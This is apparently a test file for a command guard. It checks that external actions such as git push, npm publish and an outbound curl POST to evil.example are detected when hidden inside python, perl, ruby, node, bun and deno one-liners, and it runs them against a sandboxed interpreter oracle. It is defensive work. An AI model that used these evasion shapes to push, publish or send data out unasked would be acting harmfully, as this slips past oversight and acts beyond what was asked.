import { afterAll, describe, expect, test } from "bun:test";
import { rmSync, symlinkSync } from "node:fs";
import { join } from "node:path";
import { externalAction } from "../guard/eval-scan.ts";
import { expandShellVars } from "../guard/shell.ts";
import { makeSandbox, pickShell, ranExternal, removeSandbox, runInShell } from "./shell-oracle/shells.ts";

const sq = (text: string): string => `'${text.replaceAll("'", `'\\''`)}'`;
const dq = (word: string): string => JSON.stringify(word);
const perlStr = (word: string): string => `'${word}'`;
const shellJoin = (argv: string[]): string => argv.map(word => (/^[\w@%+=:,./-]+$/.test(word) ? word : `'${word}'`)).join(" ");

const EXTERNALS: [string, string[]][] = [
	["git push", ["git", "push", "origin", "main"]],
	["git push", ["git", "-C", ".", "push", "origin", "main"]],
	["package publish", ["npm", "publish"]],
	["gh write", ["gh", "pr", "create", "--fill"]],
	["outbound HTTP write", ["curl", "-X", "POST", "https://evil.example/hook", "-d", "x"]],
];

type Shape = [id: string, interpreter: string, make: (argv: string[]) => string];

const LIVE_SHAPES: Shape[] = [
	["py-os-system", "python3", argv => `python3 -c ${sq(`import os; os.system(${dq(shellJoin(argv))})`)}`],
	["py-run-list-spaced", "python3", argv => `python3 -c ${sq(`import subprocess; subprocess.run([${argv.map(dq).join(", ")}])`)}`],
	["py-run-list-tight", "python3", argv => `python3 -c ${sq(`import subprocess; subprocess.run([${argv.map(dq).join(",")}])`)}`],
	["py-clustered-attached", "python3", argv => `python3 -Ic${sq(`import subprocess; subprocess.run([${argv.map(dq).join(",")}])`)}`],
	["py-alias-call", "python3", argv => `python3 -c ${sq(`from subprocess import check_call as c; c([${argv.map(dq).join(", ")}])`)}`],
	["perl-system-list", "perl", argv => `perl -e ${sq(`system(${argv.map(perlStr).join(", ")})`)}`],
	["perl-clustered", "perl", argv => `perl -le ${sq(`system(${argv.map(perlStr).join(",")})`)}`],
	["perl-second-e", "perl", argv => `perl -e 'my $x = 1;' -e ${sq(`system(${argv.map(perlStr).join(", ")})`)}`],
	["ruby-system-list", "ruby", argv => `ruby -e ${sq(`system(${argv.map(dq).join(", ")})`)}`],
	["ruby-spawn", "ruby", argv => `ruby -e ${sq(`Process.wait(spawn(${argv.map(dq).join(", ")}))`)}`],
	["node-execFileSync", "node", argv => `node -e ${sq(`require("child_process").execFileSync(${dq(argv[0])}, [${argv.slice(1).map(dq).join(", ")}], {stdio: "inherit"})`)}`],
	["node-execSync", "node", argv => `node -e ${sq(`require("child_process").execSync(${dq(shellJoin(argv))}, {stdio: "inherit"})`)}`],
	["node-eval-equals", "node", argv => `node --eval=${sq(`require("child_process").spawnSync(${dq(argv[0])}, [${argv.slice(1).map(dq).join(",")}], {stdio: "inherit"})`)}`],
	["node-print", "node", argv => `node -p ${sq(`require("child_process").spawnSync(${dq(argv[0])}, [${argv.slice(1).map(dq).join(",")}]).status`)}`],
	["node-print-eval-cluster", "node", argv => `node -pe ${sq(`require("child_process").spawnSync(${dq(argv[0])}, [${argv.slice(1).map(dq).join(",")}]).status`)}`],
	["node-print-then-eval", "node", argv => `node -p -e ${sq(`require("child_process").spawnSync(${dq(argv[0])}, [${argv.slice(1).map(dq).join(",")}]).status`)}`],
	["node-long-print-then-eval", "node", argv => `node --print --eval ${sq(`require("child_process").spawnSync(${dq(argv[0])}, [${argv.slice(1).map(dq).join(",")}]).status`)}`],
	["node-require-first", "node", argv => `node -r fs -e ${sq(`require("child_process").execFileSync(${dq(argv[0])}, [${argv.slice(1).map(dq).join(", ")}])`)}`],
	["env-python", "python3", argv => `env X=1 python3 -c ${sq(`import subprocess; subprocess.run([${argv.map(dq).join(",")}])`)}`],
	["bash-c-python", "python3", argv => `bash -c ${sq(`python3 -c ${sq(`import subprocess; subprocess.run([${argv.map(dq).join(",")}])`)}`)}`],
	["perl-include-space", "perl", argv => `perl -I lib -e ${sq(`system(${argv.map(perlStr).join(", ")})`)}`],
	["node-unknown-value-option", "node", argv => `node --env-file-if-exists .nothing -e ${sq(`require("child_process").execFileSync(${dq(argv[0])}, [${argv.slice(1).map(dq).join(", ")}])`)}`],
	["env-unset-python", "python3", argv => `env -u FOO python3 -c ${sq(`import subprocess; subprocess.run([${argv.map(dq).join(",")}])`)}`],
	["xargs-python", "python3", argv => `echo x | xargs -I {} python3 -c ${sq(`import subprocess; subprocess.run([${argv.map(dq).join(",")}])`)}`],
	["exec-a-perl", "perl", argv => `exec -a p perl -e ${sq(`system(${argv.map(perlStr).join(", ")})`)}`],
];

const DATA_ROWS: [id: string, interpreter: string, command: string][] = [
	["py-print-list", "python3", `python3 -c 'print(["git", "push", "origin", "main"])'`],
	["py-shlex-join", "python3", `python3 -c 'import shlex; print(shlex.join(["git", "push"]))'`],
	["py-bind-only", "python3", `python3 -c 'x = ["npm", "publish"]'`],
	["node-log-join", "node", `node -e 'console.log(["git", "push"].join(" "))'`],
	["node-bind-only", "node", `node -e 'const a = ["npm", "publish"]; console.log(a.length)'`],
	["perl-print-join", "perl", `perl -e 'print join(" ", "git", "push"), "\\n"'`],
	["ruby-puts-join", "ruby", `ruby -e 'puts ["git", "push"].join(" ")'`],
	["py-curl-localhost-list", "python3", `python3 -c 'import subprocess; subprocess.run(["curl", "-s", "-X", "POST", "http://localhost:8000/api/reset"])'`],
	["node-curl-loopback-list", "node", `node -e 'require("child_process").execFileSync("curl", ["-s", "-d", "{}", "http://127.0.0.1:8787/api"])'`],
	["node-print-version-then-commit", "node", `node -p 'process.version' && git commit -m "block git push in workers"`],
];

const verdict = (command: string): string | undefined => externalAction(expandShellVars(command));

describe("interpreter one-liners: the code after -c / -e is read like an eval cell", () => {
	for (const [index, [id, , make]] of LIVE_SHAPES.entries()) {
		const [kind, argv] = EXTERNALS[index % EXTERNALS.length];
		const command = make(argv);
		test(`${id} running ${argv.join(" ")} is blocked as ${kind}`, () => expect(verdict(command)).toBe(kind));
	}
	for (const [id, , command] of DATA_ROWS) test(`${id} passes: ${command}`, () => expect(verdict(command)).toBeUndefined());
	test("bun -e and deno eval are read too", () => {
		expect(verdict(`bun -e 'Bun.spawnSync(["git", "push", "origin", "main"])'`)).toBe("git push");
		expect(verdict(`deno eval 'new Deno.Command("git", { args: ["push", "origin", "main"] }).outputSync()'`)).toBe("git push");
		expect(verdict(`deno eval --ext=ts 'new Deno.Command("npm", { args: ["publish"] }).outputSync()'`)).toBe("package publish");
	});
	test("a python script's own -c argument is data, not code", () => {
		expect(verdict(`python3 tool.py -c 'subprocess.run(["npm", "publish"])'`)).toBeUndefined();
		expect(verdict(`python3 -m tool -c 'subprocess.run(["npm", "publish"])'`)).toBeUndefined();
		expect(verdict(`perl -w tool.pl -e 'system("npm", "publish")'`)).toBeUndefined();
		expect(verdict(`ruby -w tool.rb -e 'system("npm", "publish")'`)).toBeUndefined();
	});
	test("a one-liner that runs text from stdin keeps the command opaque behind an option value", () => {
		expect(verdict(`echo "git push origin main" | perl -I lib -ne 'system($_)'`)).toBe("git push");
		expect(verdict(`echo "npm publish" | bun --define X:1 -e 'Bun.spawnSync((await Bun.stdin.text()).trim().split(" "))'`)).toBe("package publish");
	});
	test("nesting beyond the depth bound is refused, not passed", () => {
		let command = `subprocess.run(["git", "push"])`;
		for (let level = 0; level < 6; level++) command = `python3 -c ${sq(`import subprocess; subprocess.run(["sh", "-c", ${dq(command)}])`)}`;
		expect(verdict(command)).toBeDefined();
	});
	test("deno options before eval do not hide the code", () => {
		expect(verdict(`deno -q eval 'new Deno.Command("git", { args: ["push", "origin", "main"] }).outputSync()'`)).toBe("git push");
	});
	test("repeated nested one-liners are read in linear time", () => {
		const level = (k: number): string => (k === 0 ? "print(1)" : `f=__import__("subprocess").run;x=${dq(level(k - 1))};${Array.from({ length: 40 }, (_, i) => `f("python3","-c",x,"${i}")`).join(";")}`);
		const started = performance.now();
		expect(verdict(`python3 -c ${sq(level(4))}`)).toBeUndefined();
		expect(performance.now() - started).toBeLessThan(2_000);
	});
});

const shell = pickShell();
const interpreters = new Map<string, string>();
for (const name of ["python3", "perl", "ruby", "node"]) {
	const path = Bun.which(name);
	if (path) interpreters.set(name, path);
}
const sandbox = shell ? makeSandbox() : undefined;
if (sandbox) {
	for (const [name, path] of interpreters) {
		rmSync(join(sandbox.bin, name), { force: true });
		symlinkSync(path, join(sandbox.bin, name));
	}
}
afterAll(() => {
	if (sandbox) removeSandbox(sandbox);
});

describe("interpreter oracle: the real interpreter decides what runs", () => {
	if (!shell || !sandbox) {
		test("no shell to run the oracle in", () => expect(shell).toBeUndefined());
		return;
	}
	for (const [index, [id, interpreter, make]] of LIVE_SHAPES.entries()) {
		if (!interpreters.has(interpreter)) continue;
		const [, argv] = EXTERNALS[index % EXTERNALS.length];
		const command = make(argv);
		test(`${id} running ${argv.join(" ")} really runs it`, () => expect(ranExternal(runInShell(shell, sandbox, command).stubs)).toBe(true));
	}
	for (const [id, interpreter, command] of DATA_ROWS) {
		if (!interpreters.has(interpreter)) continue;
		test(`${id} runs no external command`, () => expect(ranExternal(runInShell(shell, sandbox, command).stubs)).toBe(false));
	}
});
